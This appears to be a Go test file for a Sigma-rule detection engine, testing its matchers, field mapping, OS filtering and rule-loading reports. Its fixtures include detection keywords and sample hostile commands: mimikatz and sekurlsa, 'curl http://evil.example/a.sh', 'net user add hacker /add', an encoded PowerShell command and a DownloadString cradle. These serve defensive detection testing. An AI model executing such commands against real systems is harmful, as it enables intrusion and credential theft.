package sigma

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// matchOf 用原值与其小写形式调用 matcher，与运行期路径一致。
func matchOf(m matcher, v string) bool { return m.match(v, strings.ToLower(v)) }

// --- buildMatcher 修饰符 ---

func TestBuildRegexModifiers(t *testing.T) {
	// 默认全词锚定、大小写不敏感
	re, err := buildMatcher("cmd.exe", map[string]bool{})
	if err != nil {
		t.Fatal(err)
	}
	if !matchOf(re, "cmd.exe") {
		t.Error("全词锚定应命中完全相等的值")
	}
	if matchOf(re, "C:\\Windows\\cmd.exe") {
		t.Error("全词锚定不应命中带路径前缀的值")
	}

	contains, _ := buildMatcher("powershell", map[string]bool{"contains": true})
	if !matchOf(contains, "C:\\Windows\\System32\\powershell.exe") {
		t.Error("contains 应命中子串")
	}

	start, _ := buildMatcher("C:\\", map[string]bool{"startswith": true})
	if !matchOf(start, "C:\\Windows\\cmd.exe") {
		t.Error("startswith 应命中前缀")
	}
	if matchOf(start, "D:\\cmd.exe") {
		t.Error("startswith 不应命中不匹配前缀")
	}

	end, _ := buildMatcher(".exe", map[string]bool{"endswith": true})
	if !matchOf(end, "cmd.exe") {
		t.Error("endswith 应命中后缀")
	}
	if matchOf(end, "cmd.exe;ls") {
		t.Error("endswith 不应命中不匹配后缀")
	}
}

func TestBuildRegexWildcards(t *testing.T) {
	re, err := buildMatcher("*.exe", map[string]bool{})
	if err != nil {
		t.Fatal(err)
	}
	if !matchOf(re, "cmd.exe") || !matchOf(re, "powershell.EXE") {
		t.Error("通配符 * 应命中任意前缀")
	}

	q, _ := buildMatcher("bas?.exe", map[string]bool{})
	if !matchOf(q, "bash.exe") {
		t.Error("通配符 ? 应命中单字符")
	}
	if matchOf(q, "bashex.exe") {
		t.Error("通配符 ? 不应命多字符")
	}
}

func TestBuildRegexRawMode(t *testing.T) {
	re, err := buildMatcher(`^[\w]+\.\d+$`, map[string]bool{"re": true})
	if err != nil {
		t.Fatal(err)
	}
	if !matchOf(re, "abc.123") || matchOf(re, "abc.x") {
		t.Error("re 修饰符应原样按正则匹配")
	}
	if _, err := buildMatcher(`(unclosed`, map[string]bool{"re": true}); err == nil {
		t.Error("非法正则应报错")
	}
}

// --- resolve / fieldTest ---

func TestResolve(t *testing.T) {
	raw := map[string]any{
		"process": map[string]any{
			"file": map[string]any{"path": "C:\\bin\\x.exe", "name": "x.exe"},
		},
		"count": int64(3),
		"nil":   nil,
	}
	if v, ok := resolve(raw, []string{"process", "file", "path"}); !ok || v != "C:\\bin\\x.exe" {
		t.Errorf("resolve 嵌套字段 = %q, %v", v, ok)
	}
	if _, ok := resolve(raw, []string{"process", "file", "missing"}); ok {
		t.Error("缺失字段应返回 !ok")
	}
	if v, ok := resolve(raw, []string{"count"}); !ok || v != "3" {
		t.Errorf("resolve 非字符串标量应格式化为字面量，得到 %q, %v", v, ok)
	}
	if _, ok := resolve(raw, []string{"nil"}); ok {
		t.Error("nil 值应视为缺失")
	}
}

func TestFieldTestMatches(t *testing.T) {
	raw := map[string]any{
		"process": map[string]any{
			"cmd_line": "powershell -enc ZWNobyBoaQ==",
		},
	}
	// 字段路径按 fieldMap 映射：commandline -> process.cmd_line
	pwsh, _ := buildMatcher("powershell", map[string]bool{"contains": true})
	t1 := fieldTest{path: []string{"process", "cmd_line"}, patterns: [][]matcher{{pwsh}}}
	if !t1.matches(raw) {
		t.Error("contains 单值应命中")
	}

	// 多值 OR
	prog, _ := buildMatcher("bash", map[string]bool{"contains": true})
	t2 := fieldTest{path: []string{"process", "cmd_line"}, patterns: [][]matcher{{pwsh}, {prog}}}
	if !t2.matches(raw) {
		t.Error("多值 OR 有一个命中即可")
	}
	if t2.matchAll {
		t.Error("matchAll 默认应为 false")
	}

	// matchAll：多值全部命中
	enc, _ := buildMatcher("enc", map[string]bool{"contains": true})
	t3 := fieldTest{path: []string{"process", "cmd_line"}, patterns: [][]matcher{{pwsh}, {enc}}, matchAll: true}
	if !t3.matches(raw) {
		t.Error("matchAll 全部命中应为 true")
	}
	t4 := fieldTest{path: []string{"process", "cmd_line"}, patterns: [][]matcher{{pwsh}, {prog}}, matchAll: true}
	if t4.matches(raw) {
		t.Error("matchAll 有未命中应为 false")
	}

	// expectNull：字段缺失通过，存在则不通过
	nullOK := fieldTest{path: []string{"process", "absent"}, expectNull: true}
	if !nullOK.matches(raw) {
		t.Error("expectNull 且字段缺失应为 true")
	}
	nullBad := fieldTest{path: []string{"process", "cmd_line"}, expectNull: true}
	if nullBad.matches(raw) {
		t.Error("expectNull 且字段存在应为 false")
	}
}

func TestEvaluateFieldCacheIsPerEvent(t *testing.T) {
	first, err := Compile([]byte(reloadRuleA))
	if err != nil {
		t.Fatal(err)
	}
	second, err := Compile([]byte(reloadRuleB))
	if err != nil {
		t.Fatal(err)
	}
	keyword, err := Compile([]byte("id: keyword\ntitle: keyword\nlogsource: {category: process_creation}\ndetection:\n  selection: [marker]\n  condition: selection\n"))
	if err != nil {
		t.Fatal(err)
	}
	state := &engineState{rules: []*Rule{first, second, keyword}, byID: map[string]*Rule{first.ID: first, second.ID: second, keyword.ID: keyword}}
	state.index()
	engine := &Engine{}
	engine.state.Store(state)
	raw := map[string]any{"process": map[string]any{"cmd_line": "run aaa now"}}
	if hits := engine.Evaluate(1007, "", raw); len(hits) != 1 || hits[0].ID != first.ID {
		t.Fatalf("aaa 应只命中第一条规则: %v", ruleIDs(hits))
	}
	raw["process"].(map[string]any)["cmd_line"] = "run bbb now"
	if hits := engine.Evaluate(1007, "", raw); len(hits) != 1 || hits[0].ID != second.ID {
		t.Fatalf("更新事件字段后 bbb 应只命中第二条规则: %v", ruleIDs(hits))
	}
	if hits := engine.Evaluate(1007, "", map[string]any{}); len(hits) != 0 {
		t.Fatalf("缺失字段不应沿用上一条事件的缓存: %v", ruleIDs(hits))
	}
	if hits := engine.Evaluate(1007, "", map[string]any{"message": "MARKER"}); len(hits) != 1 || hits[0].ID != keyword.ID {
		t.Fatalf("全文缓存应使用当前事件: %v", ruleIDs(hits))
	}
	if hits := engine.Evaluate(1007, "", map[string]any{}); len(hits) != 0 {
		t.Fatalf("全文缓存不应保留上一条事件: %v", ruleIDs(hits))
	}
	for i := range 8 {
		t.Run(fmt.Sprint(i), func(t *testing.T) {
			t.Parallel()
			text, want := "AAA", first.ID
			if i%2 != 0 {
				text, want = "BBB", second.ID
			}
			input := map[string]any{"process": map[string]any{"cmd_line": text}}
			for range 100 {
				if hits := engine.Evaluate(1007, "", input); len(hits) != 1 || hits[0].ID != want {
					t.Fatalf("并发事件不应共享字段缓存: %v", ruleIDs(hits))
				}
			}
		})
	}
}

// --- selection：分支 OR / 字段 AND / 关键字 ---

func selectionFrom(raw string) selection {
	var m map[string]any
	if err := json.Unmarshal([]byte(raw), &m); err != nil {
		panic(err)
	}
	s, err := compileSelection(m)
	if err != nil {
		panic(err)
	}
	return s
}

func TestSelectionBranchOR(t *testing.T) {
	// 值列表（map 里是并列项）→ OR；含 contains 关键字其中一项命中即可
	sel := selectionFrom(`{"commandline|contains": ["powershell", "bash"]}`)
	raw := map[string]any{"process": map[string]any{"cmd_line": "run powershell -c x"}}
	if !sel.matches(&evalCtx{raw: raw}) {
		t.Error("任一 OR 分支命中应为 true")
	}
	raw2 := map[string]any{"process": map[string]any{"cmd_line": "run python"}}
	if sel.matches(&evalCtx{raw: raw2}) {
		t.Error("两个分支都没命中应为 false")
	}
}

func TestSelectionKeyword(t *testing.T) {
	// 标量列表 → 关键字全文匹配
	s, err := compileSelection([]any{"mimikatz", "sekurlsa"})
	if err != nil {
		t.Fatal(err)
	}
	if len(s.keywords) != 2 {
		t.Fatalf("期望 2 个关键字，得到 %d", len(s.keywords))
	}
	raw := map[string]any{
		"process": map[string]any{"cmd_line": "run legitim.exe"},
		"query":   map[string]any{"hostname": "mimikatz-dns.example.com"},
	}
	if !s.matches(&evalCtx{raw: raw}) {
		t.Error("关键字命中任意字段应为 true")
	}
	if s.matches(&evalCtx{raw: map[string]any{"process": map[string]any{"cmd_line": "nothing here"}}}) {
		t.Error("关键字都没命中应为 false")
	}

	// 单个字符串 selection 也是关键字
	s2, err := compileSelection("attack")
	if err != nil {
		t.Fatal(err)
	}
	if ln := len(s2.keywords); ln != 1 {
		t.Fatalf("单个字符串选择应为 1 个关键字，得到 %d", ln)
	}
}

func TestFlatten(t *testing.T) {
	raw := map[string]any{
		"process": map[string]any{"cmd_line": "a", "pid": int64(7)},
		"query":   map[string]any{"hostname": "b"},
		"list":    []any{"x", "y"},
		"nil":     nil,
	}
	flat := flatten(raw)
	for _, sub := range []string{"a", "b", "x", "7"} {
		if !strings.Contains(flat, sub) {
			t.Errorf("flatten 应包含 %q，实际 %q", sub, flat)
		}
	}
}

// --- compileFieldTest 字段映射 ---

func TestFieldMapApplied(t *testing.T) {
	// Sigma 标准字段名映射到 OCSF dot path
	sel := selectionFrom(`{"commandline|contains": "powershell"}`)
	if sel.branches[0][0].path[0] != "process" {
		t.Errorf("commandline 应映射到 process.*，得到 %v", sel.branches[0][0].path)
	}
	sel2 := selectionFrom(`{"destinationip": "1.2.3.4"}`)
	if sel2.branches[0][0].path[0] != "dst_endpoint" {
		t.Errorf("destinationip 应映射到 dst_endpoint.*，得到 %v", sel2.branches[0][0].path)
	}
}

func TestIngestedClass(t *testing.T) {
	if _, ok := IngestedClass(1007); !ok {
		t.Error("1007 进程活动应有采集来源")
	}
	if _, ok := IngestedClass(1001); !ok {
		t.Error("1001 文件事件应有采集来源（agent inotify）")
	}
	if _, ok := IngestedClass(1005); !ok {
		t.Error("1005 模块加载应有采集来源（agent /proc/modules diff）")
	}
}

// --- Evaluate 端到端 ---

func TestEvaluate(t *testing.T) {
	dir := t.TempDir()
	files := []struct {
		name string
		body string
	}{
		{
			"proc_mimikatz.yml",
			`id: e-mimikatz
title: Mimikatz execution
logsource:
  category: process_creation
level: critical
detection:
  selection:
    CommandLine|contains: 'mimikatz'
  condition: selection
`,
		},
		{
			// 关键字 selection + 聚合量词
			"dns_susp.yml",
			`id: e-dns
title: Suspicious DNS
logsource:
  category: dns
detection:
  selection:
    - 'pastebin'
    - 'evil.com'
  filter:
    QueryName|contains: 'blob.core.windows.net'
  condition: selection and not filter
`,
		},
		{
			// 多个 selection + all of
			"multi.yml",
			`id: e-multi
title: Multi selection rule
logsource:
  category: process_creation
detection:
  selection_a:
    CommandLine|contains: 'net user'
  selection_b:
    CommandLine|contains: 'add'
  condition: all of selection_*
`,
		},
		{
			// 无 category，仅限定 product=linux → class 不限（ClassUID 0）
			"lin_dll.yml",
			`id: e-lin
title: Linux dll only
logsource:
  product: linux
detection:
  selection:
    targetfilename|endswith: '.dll'
  condition: selection
`,
		},
	}

	for _, f := range files {
		path := filepath.Join(dir, f.name)
		if err := os.WriteFile(path, []byte(f.body), 0o644); err != nil {
			t.Fatal(err)
		}
	}

	eng := LoadDir(dir)
	if got := len(eng.load().rules); got != 4 {
		t.Fatalf("期望加载 4 条规则，得到 %d", got)
	}

	// 进程事件：mimikatz 命中
	procRaw := map[string]any{
		"process": map[string]any{"cmd_line": "rundll32 mimikatz full",
			"file": map[string]any{"path": "/x/mimikatz.exe"}},
	}
	hits := eng.Evaluate(1007, "", procRaw)
	ids := ruleIDs(hits)
	if !containsStr(ids, "e-mimikatz") {
		t.Errorf("mimikatz 规则应命中进程事件，实际 %v", ids)
	}
	if containsStr(ids, "e-dns") {
		t.Errorf("DNS 规则不应命中进程事件（class 过滤），实际 %v", ids)
	}
	// multi：需要两个 selection 都命中（net user + add）
	if containsStr(ids, "e-multi") {
		t.Errorf("multi 未同时满足两个 selection，不应命中，实际 %v", ids)
	}
	// e-lin：class 不限，且 targetfilename .dll 结尾——但 cmd_line 不含 .dll 路径
	if containsStr(ids, "e-lin") {
		t.Errorf("e-lin 不应命中（无 .dll 结尾字段），实际 %v", ids)
	}

	// multi 两个 selection 都命中
	procRaw2 := map[string]any{
		"process": map[string]any{"cmd_line": "net user add hacker /add"},
	}
	ids2 := ruleIDs(eng.Evaluate(1007, "", procRaw2))
	if !containsStr(ids2, "e-multi") {
		t.Errorf("multi 两 selection 均命中应生效，实际 %v", ids2)
	}

	// DNS 事件：命中 dns_susp（命中关键字且不匹配 filter）
	dnsRaw := map[string]any{
		"query": map[string]any{"hostname": "evil.com.pasteband.example"},
	}
	ids3 := ruleIDs(eng.Evaluate(4003, "", dnsRaw))
	if !containsStr(ids3, "e-dns") {
		t.Errorf("DNS 规则应命中，实际 %v", ids3)
	}
	// filter 命中 → not filter 使整条不命中
	dnsFiltered := map[string]any{
		"query": map[string]any{"hostname": "pastebin.blob.core.windows.net"},
	}
	if containsStr(ruleIDs(eng.Evaluate(4003, "", dnsFiltered)), "e-dns") {
		t.Error("filter 命中时应被排除")
	}
}

// product 按操作系统过滤：不匹配的 OS 事件被跳过，空串不限制。
func TestEvaluateOSFilter(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "lin.yml"), []byte(`
id: e-lin
logsource:
  product: linux
detection:
  selection:
    targetfilename|endswith: '.dll'
  condition: selection
`), 0o644)
	os.WriteFile(filepath.Join(dir, "any.yml"), []byte(`
id: e-any
logsource:
  category: process_creation
detection:
  selection:
    commandline|contains: 'x'
  condition: selection
`), 0o644)
	t.Cleanup(func() { os.RemoveAll("testdata") })

	eng := LoadDir(dir)
	dllRaw := map[string]any{"file": map[string]any{"path": "evil.dll"}}

	// os 匹配 → 命中
	if !containsStr(ruleIDs(eng.Evaluate(1007, "linux", dllRaw)), "e-lin") {
		t.Error("os=linux 时 product=linux 规则应命中")
	}
	// os 不匹配 → 跳过
	if containsStr(ruleIDs(eng.Evaluate(1007, "windows", dllRaw)), "e-lin") {
		t.Error("os=windows 时 product=linux 规则不应命中")
	}
	// os 未知（空串）→ 不限制，命中
	if !containsStr(ruleIDs(eng.Evaluate(1007, "", dllRaw)), "e-lin") {
		t.Error("os 空串时不应做 product 过滤")
	}
	// 无 product 的规则不受 os 限制
	proc := map[string]any{"process": map[string]any{"cmd_line": "px"}}
	if !containsStr(ruleIDs(eng.Evaluate(1007, "windows", proc)), "e-any") {
		t.Error("无 product 规则应在任意 os 命中")
	}
}

func ruleIDs(rules []*Rule) []string {
	out := make([]string, 0, len(rules))
	for _, r := range rules {
		out = append(out, r.ID)
	}
	return out
}

func containsStr(list []string, s string) bool {
	for _, v := range list {
		if v == s {
			return true
		}
	}
	return false
}

// --- LoadDirReport 统计与错误分类 ---

func TestLoadDirReport(t *testing.T) {
	dir := t.TempDir()
	write := func(name, body string) {
		t.Helper()
		path := filepath.Join(dir, name)
		if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write("good.yml", `
id: good
title: Good rule
logsource:
  category: process_creation
detection:
  selection:
    commandline|contains: x
  condition: selection
`)
	write("agg.yml", `
detection:
  condition: 'selection | count() > 3'
`)
	write("yaml.bad.yml", "id: [unclosed")
	write("noclass.yml", `
title: No logsource
detection:
  selection: {commandline|contains: x}
  condition: selection
`)
	write("emptylog.yml", `
id: el
logsource: {}
detection:
  selection: {commandline|contains: x}
  condition: selection
`)
	write("badproduct.yml", `
id: bp
logsource:
  product: zeek
detection:
  selection: {commandline|contains: x}
  condition: selection
`)
	write("README.md", "not a rule") // 非 yml 应忽略
	t.Cleanup(func() { os.RemoveAll("testdata") })

	_, report := LoadDirReport(dir)
	// Total 只数 yml/yaml，不数 README.md
	if report.Total != 6 {
		t.Errorf("Total = %d, want 6", report.Total)
	}
	// 只有 good 能加载（noclass 缺 logsource、emptylog/badproduct 不过关）
	if report.Loaded != 1 {
		t.Errorf("Loaded = %d, want 1", report.Loaded)
	}
	if report.ByClass[0] != 0 {
		t.Errorf("ByClass[0] = %d, want 0", report.ByClass[0])
	}
	if report.ByClass[1007] != 1 {
		t.Errorf("ByClass[1007] = %d, want 1", report.ByClass[1007])
	}
	// agg 统计型、yaml.bad YAML 解析失败
	if len(report.Skipped["暂不支持统计型条件"]) != 1 {
		t.Errorf("统计型规则未按类别统计，Skipped=%v", report.Skipped)
	}
	if len(report.Skipped["YAML 解析失败"]) != 1 {
		t.Errorf("YAML 错误未分类，Skipped=%v", report.Skipped)
	}
	// logsource 缺失与未限定、未知 product 各有分类
	if len(report.Skipped["缺少 logsource"]) != 1 {
		t.Errorf("缺 logsource 未分类，Skipped=%v", report.Skipped)
	}
	if len(report.Skipped["logsource 未限定 category 或 product"]) != 1 {
		t.Errorf("空 logsource 未分类，Skipped=%v", report.Skipped)
	}
	if len(report.Skipped["数据源未覆盖: product=zeek"]) != 1 {
		t.Errorf("未知 product 未分类，Skipped=%v", report.Skipped)
	}
}

func TestTitleOf(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "t.yml"), []byte(`
id: t-1
logsource:
  category: process_creation
title: My Title
detection:
  selection: {commandline|contains: x}
  condition: selection
`), 0o644)
	t.Cleanup(func() { os.RemoveAll("testdata") })

	eng := LoadDir(dir)
	if got := eng.TitleOf("t-1"); got != "My Title" {
		t.Errorf("TitleOf = %q, want %q", got, "My Title")
	}
	if got := eng.TitleOf("nope"); got != "" {
		t.Errorf("未知 ID 的 TitleOf 应为空，得到 %q", got)
	}
	// 情报命中没有规则文件，按 intel:<类别>:<值> 给可读标题；认不出的类别仍为空
	for id, want := range map[string]string{
		"intel:ip:176.120.22.61": "威胁情报命中：IP 176.120.22.61",
		"intel:domain:evil.test": "威胁情报命中：域名 evil.test",
		"intel:hash:ab12":        "威胁情报命中：文件哈希 ab12",
		"intel:url:http://x":     "",
		"intel:ip:":              "",
		"notintel:ip:1.2.3.4":    "",
	} {
		if got := eng.TitleOf(id); got != want {
			t.Errorf("TitleOf(%q) = %q, want %q", id, got, want)
		}
	}
}

// Sigma 的 Initiated true/false 对上事件的 outbound/inbound；User 由信封上的用户名补到 actor.user.name
func TestValueMapAndActor(t *testing.T) {
	dir := t.TempDir()
	for name, body := range map[string]string{
		"net.yml":  "title: t\nid: v-net\nlogsource:\n  category: network_connection\n  product: linux\ndetection:\n  selection:\n    Initiated: 'true'\n    DestinationPort: 4444\n  condition: selection\nlevel: high\n",
		"user.yml": "title: t\nid: v-user\nlogsource:\n  category: process_creation\n  product: linux\ndetection:\n  selection:\n    User: root\n    CommandLine|contains: whoami\n  condition: selection\nlevel: high\n",
	} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	e := LoadDir(dir)
	hit := func(class int, raw map[string]any) bool { return len(e.Evaluate(class, "linux", raw)) > 0 }
	conn := func(dir string) map[string]any {
		return map[string]any{"connection_info": map[string]any{"direction": dir}, "dst_endpoint": map[string]any{"port": 4444.0}}
	}
	if !hit(4001, conn("outbound")) || hit(4001, conn("inbound")) {
		t.Error("Initiated: 'true' 应只命中出站")
	}
	proc := map[string]any{"process": map[string]any{"cmd_line": "whoami"}}
	if hit(1007, proc) {
		t.Error("没有用户名时 User 条件不应满足")
	}
	WithActor(proc, "root")
	if !hit(1007, proc) {
		t.Error("补上用户名后 User 条件应满足")
	}
}

// cidr 按网段匹配地址；windash 让 - 与 / 及各种长破折号写法的参数都能匹配；正则标志 m / s 生效
func TestCIDRWindashRegexFlags(t *testing.T) {
	cidr := selectionFrom(`{"destinationip|cidr": ["10.0.0.0/8", "fd00::/8"]}`)
	for ip, want := range map[string]bool{"10.1.2.3": true, "::ffff:10.1.2.3": true, "fd00::5": true, "11.0.0.1": false, "not-ip": false} {
		if got := cidr.branches[0][0].matches(map[string]any{"dst_endpoint": map[string]any{"ip": ip}}); got != want {
			t.Errorf("cidr %s: got %v", ip, got)
		}
	}
	dash := selectionFrom(`{"commandline|windash|contains": " -enc "}`)
	for _, cmd := range []string{"powershell -enc AAA", "powershell /enc AAA", "powershell –enc AAA"} {
		if !dash.branches[0][0].matches(map[string]any{"process": map[string]any{"cmd_line": cmd + " "}}) {
			t.Errorf("windash 应匹配 %q", cmd)
		}
	}
	multi := selectionFrom(`{"commandline|re|m": "^second$"}`)
	if !multi.branches[0][0].matches(map[string]any{"process": map[string]any{"cmd_line": "first\nsecond"}}) {
		t.Error("re|m 应按行匹配")
	}
	if _, err := compileFieldTest("destinationip|cidr", "10.0.0.0/33"); err == nil {
		t.Error("非法网段应拒绝加载")
	}
}

// Rule.Matches 单规则独立求值：校验类别过滤、操作系统过滤、单事件匹配与时序规则排除。
func TestRuleMatchesSingleRule(t *testing.T) {
	dir := t.TempDir()
	ruleBody := `
id: bt-rule-1
title: Suspicious curl download
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    CommandLine|contains: 'curl http://'
  condition: selection
level: medium
`
	if err := os.WriteFile(filepath.Join(dir, "bt.yml"), []byte(ruleBody), 0o600); err != nil {
		t.Fatal(err)
	}
	eng := LoadDir(dir)
	rules := eng.Rules()
	if len(rules) != 1 {
		t.Fatalf("expected 1 rule, got %d", len(rules))
	}
	r := rules[0]
	hitRaw := map[string]any{"process": map[string]any{"cmd_line": "curl http://evil.example/a.sh"}}
	missRaw := map[string]any{"process": map[string]any{"cmd_line": "ls -la"}}

	if !r.Matches(1007, "linux", hitRaw) {
		t.Error("Matches 应命中匹配的 Linux 进程事件")
	}
	if !r.Matches(1007, "", hitRaw) {
		t.Error("资产 OS 未知时 Matches 也应求值并命中")
	}
	if r.Matches(1007, "windows", hitRaw) {
		t.Error("Linux 规则不应在 Windows 资产事件上命中")
	}
	if r.Matches(4001, "linux", hitRaw) {
		t.Error("进程规则不应在网络事件 class=4001 上命中")
	}
	if r.Matches(1007, "linux", missRaw) {
		t.Error("不满足条件的不应命中")
	}
	temporal := &Rule{ID: "seq", Kind: "sequence"}
	if temporal.Matches(1007, "linux", hitRaw) {
		t.Error("跨事件时序规则 Matches 应恒返回 false")
	}
	exitRaw := map[string]any{
		"activity_id": float64(2),
		"process":     map[string]any{"cmd_line": "curl http://evil.example/a.sh"},
	}
	if len(eng.Evaluate(1007, "linux", exitRaw)) != 0 || r.Matches(1007, "linux", exitRaw) {
		t.Error("进程退出事件（activity_id=2）不应触发 process_creation 规则")
	}
}

// windash 展开的变体之间是 OR：配合 all 时每个原始值命中任一写法即可，不能要求全部写法同时出现。
func TestWindashWithAll(t *testing.T) {
	sel := selectionFrom(`{"commandline|windash|contains|all": [" -s ", " -enc "]}`)
	cases := map[string]bool{
		"powershell -s -enc AAA ": true,
		"powershell /s /enc AAA ": true,
		"powershell –s /enc AAA ": true,
		"powershell -s AAA ":      false,
	}
	for cmd, want := range cases {
		if got := sel.branches[0][0].matches(map[string]any{"process": map[string]any{"cmd_line": cmd}}); got != want {
			t.Errorf("windash|all %q: got %v, want %v", cmd, got, want)
		}
	}
}

// Compile 拒绝引用不存在的 selection 和零匹配的聚合，不加载成恒假（not 之后恒真）。
func TestCompileRejectsUnresolvedCondition(t *testing.T) {
	for _, cond := range []string{"selection and not filter", "selection and not 1 of filter_*"} {
		_, err := Compile([]byte(`
id: c1
title: t
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    Image|endswith: /bash
  condition: ` + cond + `
`))
		if err == nil {
			t.Errorf("condition %q 应拒绝加载", cond)
		}
	}
}

// JSON 数字解出来是 float64，字段取值与关键字平铺都不能变成科学计数法。
func TestNumericFieldFormatting(t *testing.T) {
	raw := map[string]any{"process": map[string]any{"pid": float64(1234567), "cmd_line": "x"}}
	if v, _ := resolve(raw, []string{"process", "pid"}); v != "1234567" {
		t.Errorf("整数 float64 应按整数格式化，得到 %q", v)
	}
	if v, _ := resolve(map[string]any{"n": 1.5}, []string{"n"}); v != "1.5" {
		t.Errorf("小数原样保留，得到 %q", v)
	}
	if flat := flatten(raw); !strings.Contains(flat, "1234567\n") {
		t.Errorf("平铺串里的整数应按整数格式化：%q", flat)
	}
	sel := selectionFrom(`{"processid": 1234567}`)
	if !sel.branches[0][0].matches(raw) {
		t.Error("规则里的整数应与事件里的 float64 等值命中")
	}
}

// 字段值的通配符要跨换行；关键字在平铺串里搜，不能跨字段拼出命中。
func TestWildcardNewline(t *testing.T) {
	sel := selectionFrom(`{"commandline|contains": "invoke-*download"}`)
	if !sel.branches[0][0].matches(map[string]any{"process": map[string]any{"cmd_line": "Invoke-Expression\n(New-Object Net.WebClient).DownloadString"}}) {
		t.Error("字段值里的 * 应跨换行")
	}
	kw, err := compileSelection([]any{"alpha*omega"})
	if err != nil {
		t.Fatal(err)
	}
	c := &evalCtx{raw: map[string]any{"a": "alpha", "b": "omega"}}
	if kw.matches(c) {
		t.Error("关键字通配符不应跨字段命中")
	}
}

func TestUnsupportedReason(t *testing.T) {
	cases := []struct {
		name       string
		yaml       string
		wantReason string
		wantOK     bool
	}{
		{
			name:       "未知 product",
			yaml:       "id: u1\ntitle: zeek\nlogsource:\n  product: zeek\ndetection:\n  selection: {a: b}\n  condition: selection\n",
			wantReason: "数据源未覆盖: product=zeek",
			wantOK:     true,
		},
		{
			name:       "未覆盖 category",
			yaml:       "id: u2\ntitle: pipe\nlogsource:\n  category: pipe_created\n  product: windows\ndetection:\n  selection: {PipeName: x}\n  condition: selection\n",
			wantReason: "数据源未覆盖: pipe_created",
			wantOK:     true,
		},
		{
			name:       "未实现的规范修饰符透过 selection 包装",
			yaml:       "id: u3\ntitle: mod\nlogsource:\n  category: process_creation\n  product: linux\ndetection:\n  sel_a: {CommandLine|base64offset: abc}\n  condition: sel_a\n",
			wantReason: "暂不支持修饰符: base64offset",
			wantOK:     true,
		},
		{
			name:   "拼错的修饰符算规则无效",
			yaml:   "id: u6\ntitle: typo\nlogsource:\n  category: process_creation\n  product: linux\ndetection:\n  sel: {CommandLine|contians: abc}\n  condition: sel\n",
			wantOK: false,
		},
		{
			name:       "统计型条件归并为统一原因",
			yaml:       "id: u4\ntitle: agg\nlogsource:\n  category: process_creation\n  product: linux\ndetection:\n  selection: {CommandLine: x}\n  condition: selection | count() > 5\n",
			wantReason: "暂不支持统计型条件",
			wantOK:     true,
		},
		{
			name:   "YAML 语法错不算不兼容",
			yaml:   "title: [\n",
			wantOK: false,
		},
		{
			name:   "缺少 logsource 属于规则无效",
			yaml:   "id: u5\ntitle: nols\ndetection:\n  selection: {CommandLine: x}\n  condition: selection\n",
			wantOK: false,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := Compile([]byte(tc.yaml))
			if err == nil {
				t.Fatal("预期编译失败，却成功了")
			}
			got, ok := UnsupportedReason(err)
			if ok != tc.wantOK || got != tc.wantReason {
				t.Errorf("UnsupportedReason(%v) = (%q, %v), want (%q, %v)", err, got, ok, tc.wantReason, tc.wantOK)
			}
		})
	}
}
